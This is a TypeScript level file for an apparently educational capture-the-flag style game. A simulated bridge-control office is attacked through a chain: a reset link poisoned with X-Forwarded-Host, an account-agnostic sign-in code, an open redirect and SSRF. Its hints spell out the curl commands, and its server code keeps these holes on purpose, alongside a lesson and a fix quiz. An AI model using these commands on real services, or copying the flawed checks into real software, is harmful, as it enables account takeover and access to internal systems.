import { order, setPhase } from '../common';
import { got } from '../steps';
import { cookies, json, makeReq, notFound, readBody, text, type Req, type Res } from '../../net/http';
import type { Mission } from '../types';

const RIVER = 'http://river.gromada.test';
const KEY = 'span-5-granite';

export const leap: Mission = {
  id: 'leap',
  title: { en: 'The leap', ru: 'Прыжок' },
  weakness: { name: { en: 'A reset link, somebody’s code, a redirect inside', ru: 'Ссылка на сброс, чужой код, редирект внутрь' }, cwe: 640 },
  chain: [
    { name: { en: 'Reset link built from a header', ru: 'Ссылка на сброс пароля из заголовка' }, cwe: 640 },
    { name: { en: 'Code of one account opens another', ru: 'Код от одного аккаунта открывает другой' }, cwe: 287 },
    { name: { en: 'Open redirect', ru: 'Открытый редирект' }, cwe: 601 },
    { name: { en: 'Server-side request forgery', ru: 'Подделка запросов от имени сервера' }, cwe: 918 },
  ],
  brief: {
    en: 'The last drive of the year goes over three bridges, and the patrols are so close that no bridge can be shut behind Rook. So Rook will jump, at least twice, or they will see the pier: when the leaves begin to rise, a fast car flies over the gap and a patrol stays in front of it. Bridges and lights are kept by the river office. It has a password, a code and a board that only answers inside.',
    ru: 'Последняя поездка года идёт через три моста, и патрули висят так близко, что поднять мост за Грачом не успеть. Поэтому Грач будет прыгать, хотя бы дважды, иначе увидят причал: когда створки только пошли вверх, машина на скорости перелетает щель, а патруль остаётся перед ней. Мосты и светофоры держит речная контора. У неё есть пароль, код и щит, который отвечает только изнутри.',
  },
  known: [
    { en: `The river office: {{${RIVER}/}}`, ru: `Речная контора: {{${RIVER}/}}` },
    { en: 'The keeper of the bridges signs in as {{keeper}}, reads the mail at once and opens every link in it', ru: 'Смотритель мостов входит как {{keeper}}, почту читает сразу и открывает в ней все ссылки' },
    { en: 'You have an account there too: {{guest}}, password {{guest}}. Your mail: {{http://mail.test/}}', ru: 'У тебя там тоже есть аккаунт: {{guest}}, пароль {{guest}}. Твоя почта: {{http://mail.test/}}' },
    { en: 'A site of yours writes down everybody who opens it: {{http://catch.test/}}', ru: 'Твой сайт записывает всех, кто на него зашёл: {{http://catch.test/}}' },
  ],
  hints: [
    {
      en: `Ask for a link for yourself and read your mail: {{curl -d "user=guest" ${RIVER}/forgot}}. The address in the link comes from a header of your request. Ask for the keeper and put your own site there: {{curl -H "X-Forwarded-Host: catch.test" -d "user=keeper" ${RIVER}/forgot}}`,
      ru: `Закажи ссылку себе и прочитай почту: {{curl -d "user=guest" ${RIVER}/forgot}}. Адрес в ссылке берётся из заголовка твоего запроса. Закажи её для смотрителя и подставь свой сайт: {{curl -H "X-Forwarded-Host: catch.test" -d "user=keeper" ${RIVER}/forgot}}`,
      done: got(/\/reset\?token=k-/),
    },
    {
      en: `The keeper has opened the link, and the token stands in {{http://catch.test/}}: {{curl -d "token=...&pass=new" ${RIVER}/reset}}. Signing in also takes a code. Ask for one for yourself, it comes to your mail: {{curl -d "user=guest" ${RIVER}/code}}`,
      ru: `Смотритель открыл ссылку, токен записан на {{http://catch.test/}}: {{curl -d "token=...&pass=new" ${RIVER}/reset}}. Для входа нужен ещё и код. Закажи его себе, он придёт на твою почту: {{curl -d "user=guest" ${RIVER}/code}}`,
      done: got(/password of keeper changed/),
    },
    {
      en: `The office checks that the code is right and forgets to ask whose it is: {{curl -d "user=keeper&pass=new&code=..." ${RIVER}/login}}`,
      ru: `Контора проверяет, верный ли код, а чей он, не спрашивает: {{curl -d "user=keeper&pass=new&code=..." ${RIVER}/login}}`,
      done: got(/set-cookie: who=keeper/),
    },
    {
      en: `The keeper may look at pages through {{/look?url=}}, but only at pages of the office. The office has {{/go?to=}}, which sends everybody further: {{curl "${RIVER}/look?url=${RIVER}/go?to=http://board.local/"}}`,
      ru: `Смотритель может открывать страницы через {{/look?url=}}, но только страницы конторы. А у конторы есть {{/go?to=}}, и он отправляет дальше кого угодно: {{curl "${RIVER}/look?url=${RIVER}/go?to=http://board.local/"}}`,
      done: got(new RegExp(KEY)),
    },
    {
      en: `{{curl -H "X-Key: ${KEY}" -d "signal=M-15&phase=EW" ${RIVER}/lights}} and {{curl -H "X-Key: ${KEY}" -d "bridge=B1" ${RIVER}/bridges}}. Raise a bridge when the car is one street away from it: two seconds of bell, then the leaves go up.`,
      ru: `{{curl -H "X-Key: ${KEY}" -d "signal=M-15&phase=EW" ${RIVER}/lights}} и {{curl -H "X-Key: ${KEY}" -d "bridge=B1" ${RIVER}/bridges}}. Поднимай мост, когда до него остаётся одна улица: две секунды звенит звонок, потом створки идут вверх.`,
    },
  ],
  big: {
    plan: [
      { en: 'Take over the password of the keeper', ru: 'Сменить пароль смотрителя', done: got(/password of keeper changed/) },
      { en: 'Get past the code', ru: 'Пройти проверку кода', done: got(/set-cookie: who=keeper/) },
      { en: 'Reach the board inside the office', ru: 'Добраться до щита внутри конторы', done: got(new RegExp(KEY)) },
      { en: 'Three bridges, at least two jumps. Too early and the leaves are still flat, too late and they are a wall', ru: 'Три моста, хотя бы два прыжка. Рано нажмёшь, створки ещё лежат, поздно, и это уже стена' },
    ],
  },
  route: ['W2', 'M-15', 'M-16', 'M-17', 'M-18', 'M-19', 'M-20', 'M-21', 'M-28', 'M-27', 'M-34', 'M-35', 'S6'],
  from: { kind: 'hotel', name: { en: 'Hotel Forty-four', ru: 'Гостиница «Сорок четыре»' } },
  to: { kind: 'hotel', name: { en: 'River station', ru: 'Речной вокзал' } },
  seed: 5,
  chase: { patrols: [{ gate: 'W1', after: 2 }, { gate: 'W3', after: 4 }, { gate: 'E1', after: 16 }] },
  gear: {
    stunt: { kind: 'jump', least: 2 },
    lights: true,
    bridges: [
      { id: 'B1', street: 'M-20:M-21' },
      { id: 'B2', street: 'M-27:M-28' },
      { id: 'B3', street: 'M-34:M-35' },
    ],
  },
  lesson: {
    en: 'Four doors, and each of them trusted the one before. The link trusted a header, the sign-in trusted any right code, the viewer trusted its own site, and the board trusted everybody inside. Breaking the chain at one point helps today. Each door needs a check of its own.',
    ru: 'Четыре двери, и каждая верила предыдущей. Ссылка верила заголовку, вход верил любому верному коду, просмотр верил своему сайту, а щит верил всем, кто внутри. Если разорвать цепочку в одном месте, сегодня это поможет. Но своя проверка нужна каждой двери.',
  },
  fix: {
    ask: { en: 'How should the code be checked?', ru: 'Как проверять код?' },
    options: [
      {
        code: `if (codes.has(body.code)) {
  codes.delete(body.code)   // works only once
  signIn(body.user)
}`,
        why: { en: 'Once is enough. The code of guest still opens the account of keeper.', ru: 'Одного раза хватит. Код от guest по-прежнему открывает аккаунт keeper.' },
      },
      {
        code: `const code = randomInt(10 ** 8)   // eight digits instead of four`,
        why: { en: 'Nobody has guessed it. It came by mail, to the wrong person.', ru: 'Код никто не угадывал. Его прислали почтой, только другому человеку.' },
      },
      {
        code: `const row = codes.get(body.user)
if (!row || row.code !== body.code || row.until < now()) return 401
codes.delete(body.user)
signIn(body.user)`,
        ok: true,
        why: { en: 'The code is looked up by the account that is signing in, so a code of somebody else does not fit.', ru: 'Код ищут по тому аккаунту, в который входят, и чужой не подойдёт.' },
      },
    ],
  },
  create: () => {
    const pass: Record<string, string> = { guest: 'guest', keeper: 'Vistula!1907-long' };
    const tokens = new Map<string, string>();
    const codes = new Set<string>();
    let mail: string[] = [];
    let caught: string[] = [];
    let count = 0;
    const board = (req: Req): Res => (req.path === '/' ? json(200, { board: 'bridges and lights', key: KEY, use: ['POST /bridges bridge=B1', 'POST /lights signal=M-01&phase=NS'] }) : notFound());
    return {
      hosts: {
        'mail.test': (req) => (req.path === '/' ? text(200, mail.join('\n\n') || 'No letters yet.') : notFound()),
        'catch.test': (req) => {
          if (req.path === '/') return text(200, caught.join('\n') || 'Nobody has been here yet.');
          return text(200, 'Hello.');
        },
        'river.gromada.test': (req, ctx) => {
          if (req.path === '/') {
            return text(200, 'River office: three bridges and the lights.\n\nPOST /forgot    user, a link comes by mail\nPOST /reset     token, pass\nPOST /code      user, a code comes by mail\nPOST /login     user, pass, code\nGET  /look?url= a page of this office, for the keeper\nGET  /go?to=    leads to our partners\nPOST /bridges   bridge, with X-Key\nPOST /lights    signal, phase, with X-Key\n\nThe board hangs at http://board.local/ and is seen only from inside.');
          }
          if (req.path === '/go') return req.query.to ? text(302, '', { location: req.query.to }) : json(400, { error: 'to is missing' });
          if (req.path === '/look') {
            if (cookies(req).who !== 'keeper-5f1e') return json(401, { error: 'for the keeper only' });
            const url = req.query.url ?? '';
            if (!url.startsWith(`${RIVER}/`)) return json(403, { error: 'only pages of the river office' });
            let at = url.slice(RIVER.length);
            for (let hop = 0; hop < 3 && at.startsWith('/go?to='); hop++) at = at.slice('/go?to='.length);
            if (at.startsWith('/')) return json(200, { page: `${RIVER}${at}`, text: 'River office' });
            const next = /^https?:\/\/[\w.-]+/i.test(at) ? makeReq('GET', at) : null;
            return next?.host === 'board.local' ? board(next) : json(502, { error: `cannot open ${at.slice(0, 80)}` });
          }
          if (!['/forgot', '/reset', '/code', '/login', '/bridges', '/lights'].includes(req.path)) return notFound();
          if (req.method !== 'POST') return json(405, { error: 'use POST' });
          const body = readBody(req) ?? {};
          const user = String(body.user ?? '');
          if (req.path === '/bridges' || req.path === '/lights') {
            if (req.headers['x-key'] !== KEY) return json(401, { error: 'X-Key is missing or wrong' });
            return req.path === '/bridges' ? order(ctx, 'bridge', String(body.bridge ?? '')) : setPhase(ctx, String(body.signal ?? ''), body.phase);
          }
          if (req.path === '/reset') {
            const whose = tokens.get(String(body.token ?? ''));
            if (!whose) return json(403, { error: 'this link is old or wrong' });
            if (!String(body.pass ?? '')) return json(400, { error: 'pass is missing' });
            tokens.delete(String(body.token));
            pass[whose] = String(body.pass).slice(0, 60);
            return json(200, { ok: `password of ${whose} changed` });
          }
          if (!Object.hasOwn(pass, user)) return json(404, { error: 'no such user' });
          count++;
          if (req.path === '/forgot') {
            const token = `${user === 'keeper' ? 'k' : 'g'}-${(0x51c7 + count * 0x2f35).toString(16)}`;
            const host = String(req.headers['x-forwarded-host'] ?? '') || 'river.gromada.test';
            if (!/^[\w.-]{1,60}$/.test(host)) return json(400, { error: 'bad host' });
            tokens.set(token, user);
            if (user === 'guest') mail = [...mail, `From: river office\nNew password: http://${host}/reset?token=${token}`].slice(-6);
            // The keeper opens it at once.
            else if (host === 'catch.test') caught = [...caught, `GET /reset?token=${token}   from the computer of keeper`].slice(-6);
            return json(200, { sent: `a letter to ${user}`, link: `http://${host}/reset?token=...` });
          }
          if (req.path === '/code') {
            const code = String(1000 + ((count * 2741 + 388) % 9000));
            codes.add(code);
            if (user === 'guest') mail = [...mail, `From: river office\nYour code: ${code}`].slice(-6);
            return json(200, { sent: `a code to ${user}` });
          }
          if (pass[user] !== String(body.pass ?? '')) return json(401, { error: 'wrong password' });
          if (!codes.has(String(body.code ?? ''))) return json(401, { error: 'the code is missing or wrong, POST /code sends one' });
          return json(200, { ok: `signed in as ${user}` }, { 'set-cookie': `who=${user}${user === 'keeper' ? '-5f1e' : ''}; Path=/` });
        },
      },
    };
  },
};
